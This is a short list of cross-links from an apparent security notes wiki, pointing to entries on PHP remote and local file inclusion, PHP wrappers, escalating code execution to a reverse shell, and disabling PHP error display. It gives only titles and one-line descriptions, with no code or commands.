- [[Remote-File-Inclusion(RFI)in-PHP]] — the dynamic-`include` variant of this vulnerability.
- [[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]] — turning a local inclusion sink into execution.
- Remote-Code-Execution-to-Reverse-shell — turning confirmed execution into an interactive shell.
- [[Disable-PHP-Error-Display]] — the logging configuration that makes injection attempts visible without leaking them.
